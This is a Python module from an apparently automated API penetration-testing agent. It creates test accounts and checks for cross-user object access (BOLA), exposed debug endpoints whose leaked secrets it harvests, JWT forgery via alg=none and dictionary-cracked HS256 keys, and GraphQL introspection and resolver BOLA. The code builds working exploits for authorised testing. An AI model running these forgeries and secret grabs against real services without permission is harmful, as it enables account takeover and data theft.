"""Attack module 4: mobile backend and API traffic analysis (M02-05).

Input is a machine-readable description of the API: an OpenAPI document found
during recon, or a HAR capture of the mobile app's traffic uploaded by the
operator. From that the agent derives its own test cases:

  BOLA     for every path with an {id}: can user A read user B's object?
  JWT      is the signature really checked? (alg none, guessable secret)
  debug    are management endpoints open to anonymous callers?
  GraphQL  is introspection on, and does the same BOLA exist there?

Endpoints that answer correctly are recorded as REJECTED hypotheses. That is
deliberate: it shows the agent distinguishes safe from unsafe instead of
flagging everything with an id in it.
"""
from __future__ import annotations

import re
import secrets
import time

from ..core import jwtlite
from .report import curl_for
from .verify import Evidence, Hypothesis, differential, state_change

JWT_WORDLIST = ["secret", "password", "123456", "changeme", "jwtsecret", "admin", "letmein", "s3cr3t", "qwerty",
                "key", "token", "supersecret", "admin123", "test", "default", "meridian", "mobile", "api", "jwt", "hs256"]


def _auth_endpoints(ctx):
    reg = next((e for e in ctx.mem.endpoints.values() if e.method == "POST" and re.search(r"regist|signup", e.path, re.I)), None)
    login = next((e for e in ctx.mem.endpoints.values() if e.method == "POST" and re.search(r"login|token|signin", e.path, re.I)), None)
    return reg, login


def _new_user(ctx, reg, login, tag: str) -> dict | None:
    name = f"red{tag}{secrets.token_hex(3)}"
    password = "Lab-" + secrets.token_hex(6)
    made = ctx.t.post(ctx.url(reg.path), json_body={"username": name, "password": password}, dedupe=False).json() or {}
    got = ctx.t.post(ctx.url(login.path), json_body={"username": name, "password": password}, dedupe=False).json() or {}
    if not got.get("token"):
        return None
    user = {"username": name, "password": password, "id": made.get("id") or got.get("user_id"), "token": got["token"]}
    ctx.mem.sessions[f"mobile-{tag}"] = {"username": name, "password": password, "id": user["id"], "jwt": user["token"][:24] + "..."}
    return user


def run(ctx) -> None:
    ctx.stage("exploit:mobile")
    reg, login = _auth_endpoints(ctx)
    if not (reg and login):
        ctx.log("API description has no register/login operations; mobile tests skipped", "warn")
        return
    a, b = _new_user(ctx, reg, login, "a"), _new_user(ctx, reg, login, "b")
    if not (a and b):
        ctx.log("could not obtain two API tokens", "warn")
        return
    bearer = lambda user: {"Authorization": f"Bearer {user['token']}"}

    # ------------------------------------------------------------- BOLA
    for ep in list(ctx.mem.endpoints.values()):
        if ep.method != "GET" or "{id}" not in ep.path:
            continue
        own, other = ctx.url(ep.path.replace("{id}", str(a["id"]))), ctx.url(ep.path.replace("{id}", str(b["id"])))
        hyp = Hypothesis("bola", f"GET {ep.path}", "the path carries an object id; the server may not compare it to the token's subject")
        mine = ctx.t.get(own, headers=bearer(a), dedupe=False)
        theirs = ctx.t.get(other, headers=bearer(a), dedupe=False)
        anon = ctx.t.get(other, dedupe=False)
        doc = theirs.json() or {}
        leaked = theirs.status == 200 and mine.status == 200 and str(doc.get("user_id")) == str(b["id"]) and theirs.body != mine.body
        if leaked:
            ev = differential(f"User {a['id']} requested {ep.path.replace('{id}', str(b['id']))} with their own token and received "
                              f"user {b['id']}'s data (HTTP 200). Without a token the same request gets HTTP {anon.status}.", True,
                              fields=sorted(doc))
            ctx.gate_ok(hyp, ev)
            f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": other, "path": ep.path, "param": "id"},
                           poc_steps=[{"n": 1, "action": "Log in as user A and note the bearer token"},
                                      {"n": 2, "action": "Request user B's object with A's token", "url": other, "expect": "B's data"}],
                           description=f"{ep.note or ep.path}: the object is returned for any id, whoever the token belongs to.",
                           curl=curl_for("GET", other, headers={"Authorization": "Bearer <user A token>"}), _pre_gated=True)
            ctx.mem.grant("BOLA", path=ep.path, finding_id=f["finding_id"])
        else:
            ctx.reject(hyp, Evidence.no("differential_response",
                                        f"user A asking for user B's object got HTTP {theirs.status}: ownership is enforced here"))

    # ---------------------------------------------------- debug endpoints
    for ep in list(ctx.mem.endpoints.values()):
        if ep.method == "GET" and re.search(r"(actuator|debug|env|heapdump|server-info)", ep.path, re.I):
            resp = ctx.t.get(ctx.url(ep.path), dedupe=False)
            text = resp.text
            names = sorted(set(re.findall(r"\"([A-Z][A-Z0-9_]*(?:SECRET|PASSWORD|KEY|TOKEN)[A-Z0-9_]*)\"", text)))
            hyp = Hypothesis("debug_endpoint_exposed", f"GET {ep.path}", "management endpoints are often left open")
            ev = differential(f"{ep.path} answered HTTP 200 to an anonymous caller and lists environment properties including "
                              f"{', '.join(names)}.", resp.status == 200 and bool(names), properties=names)
            if ctx.gate_ok(hyp, ev):
                f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": ""},
                               poc_steps=[{"n": 1, "action": "Request the endpoint with no credentials", "url": ctx.url(ep.path)}],
                               description="A framework management endpoint is exposed to the internet without authentication.",
                               curl=curl_for("GET", ctx.url(ep.path)), _pre_gated=True)
                secret = re.search(r"\"JWT_SECRET\"\s*:\s*\{\s*\"value\"\s*:\s*\"([^\"*]{8,})\"", text)
                if secret:
                    ctx.mem.secrets["JWT_SECRET"] = {"value": secret.group(1), "source": ep.path}
                    ctx.mem.grant("JWT_SECRET", how="leaked by the debug endpoint", finding_id=f["finding_id"])

    # ------------------------------------------------------------- JWT
    me = next((e for e in ctx.mem.endpoints.values() if e.method == "GET" and re.search(r"/me$|whoami", e.path)), None)
    head, claims = jwtlite.decode_unverified(a["token"])
    target = f"POST {login.path} (token)"
    if me:
        hyp = Hypothesis("jwt_alg_none", target, f"token header says alg={head.get('alg')}; the server may accept alg=none")
        forged = jwtlite.encode({**claims, "username": "forged-by-red", "exp": int(time.time()) + 900}, "", "none")
        resp = ctx.t.get(ctx.url(me.path), headers={"Authorization": f"Bearer {forged}"}, dedupe=False)
        ev = state_change("A token with alg=none and no signature, carrying a changed username, was accepted: the API answered "
                          f"HTTP 200 as '{(resp.json() or {}).get('username')}'.",
                          resp.status == 200 and (resp.json() or {}).get("username") == "forged-by-red")
        if ctx.gate_ok(hyp, ev):
            f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(me.path), "path": me.path, "param": "Authorization"},
                           poc_steps=[{"n": 1, "action": "Take any valid token and decode it"},
                                      {"n": 2, "action": 'Set the header to {"alg":"none"}, change a claim, drop the signature'},
                                      {"n": 3, "action": "Call the API with it", "expect": "HTTP 200"}],
                           description="The server trusts the algorithm named inside the token, so an unsigned token is accepted.",
                           _pre_gated=True)
            ctx.mem.grant("JWT_FORGE", how="alg none", alg="none", finding_id=f["finding_id"])
        hyp = Hypothesis("jwt_weak_secret", target, "HS256 tokens can be attacked offline if the key is a common word")
        cracked = next((w for w in JWT_WORDLIST if jwtlite.signature_ok(a["token"], w)), None)
        if cracked:
            forged = jwtlite.encode({**claims, "username": "forged-by-red", "exp": int(time.time()) + 900}, cracked)
            resp = ctx.t.get(ctx.url(me.path), headers={"Authorization": f"Bearer {forged}"}, dedupe=False)
            ev = state_change(f"The token's HS256 signature verifies offline with a {len(cracked)}-character dictionary word "
                              f"(found in a {len(JWT_WORDLIST)}-word list). A token re-signed with it and carrying a changed "
                              f"username was accepted (HTTP {resp.status}).",
                              resp.status == 200 and (resp.json() or {}).get("username") == "forged-by-red", wordlist_size=len(JWT_WORDLIST))
            if ctx.gate_ok(hyp, ev):
                f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(me.path), "path": me.path, "param": "Authorization"},
                               poc_steps=[{"n": 1, "action": "Capture one valid token"},
                                          {"n": 2, "action": "Try common words as the HMAC key offline until the signature matches"},
                                          {"n": 3, "action": "Sign a modified token with that key", "expect": "accepted"}],
                               description="The signing key is guessable, so anyone can mint tokens for any user or role.",
                               _pre_gated=True)
                ctx.mem.secrets["JWT_SECRET"] = {"value": cracked, "source": "offline dictionary attack"}
                ctx.mem.grant("JWT_FORGE", how="cracked secret", alg="HS256", finding_id=f["finding_id"])
        else:
            ctx.reject(hyp, Evidence.no("server_state_change", f"none of {len(JWT_WORDLIST)} common words is the signing key"))

    # --------------------------------------------------------- GraphQL
    gql = next((e for e in ctx.mem.endpoints.values() if "graphql" in e.path.lower()), None)
    if gql:
        hyp = Hypothesis("graphql_introspection", f"POST {gql.path}", "introspection reveals the whole schema to attackers")
        intro = ctx.t.post(ctx.url(gql.path), json_body={"query": "{ __schema { types { name } } }"}, dedupe=False)
        types = [t.get("name") for t in ((((intro.json() or {}).get("data") or {}).get("__schema") or {}).get("types") or [])]
        ev = differential(f"An anonymous introspection query returned the schema types {types}.", intro.status == 200 and bool(types), types=types)
        if ctx.gate_ok(hyp, ev):
            ctx.accept(hyp, ev, endpoint={"method": "POST", "url": ctx.url(gql.path), "path": gql.path, "param": "query"},
                       poc_steps=[{"n": 1, "action": "POST the introspection query with no token", "body": "{ __schema { types { name } } }"}],
                       description="GraphQL introspection is enabled in production and needs no authentication.", _pre_gated=True)
        hyp = Hypothesis("bola", f"POST {gql.path} user(id)", "the GraphQL resolver may skip the ownership check too")
        resp = ctx.t.post(ctx.url(gql.path), json_body={"query": "{ user(id: %s) { id username balance } }" % b["id"]},
                          headers=bearer(a), dedupe=False)
        got = ((resp.json() or {}).get("data") or {}).get("user") or {}
        ev = differential(f"With user {a['id']}'s token, the query user(id: {b['id']}) returned user {b['id']}'s username and balance.",
                          got.get("id") == b["id"] and got.get("username") == b["username"], fields=sorted(got))
        if ctx.gate_ok(hyp, ev):
            ctx.accept(hyp, ev, endpoint={"method": "POST", "url": ctx.url(gql.path), "path": gql.path, "param": "user(id)"},
                       poc_steps=[{"n": 1, "action": "As user A, query another user's id through GraphQL", "body": "{ user(id: <B>) { username balance } }"}],
                       description="The same missing ownership check exists in the GraphQL resolver.", title_suffix="GraphQL", _pre_gated=True)
    admin = next((e for e in ctx.mem.endpoints.values() if e.method == "GET" and "admin" in e.path.lower()), None)
    if admin:
        status = ctx.t.get(ctx.url(admin.path), headers=bearer(a), dedupe=False).status
        if status == 403:
            ctx.mem.grant("API_ADMIN_AREA", path=admin.path, claims=claims)
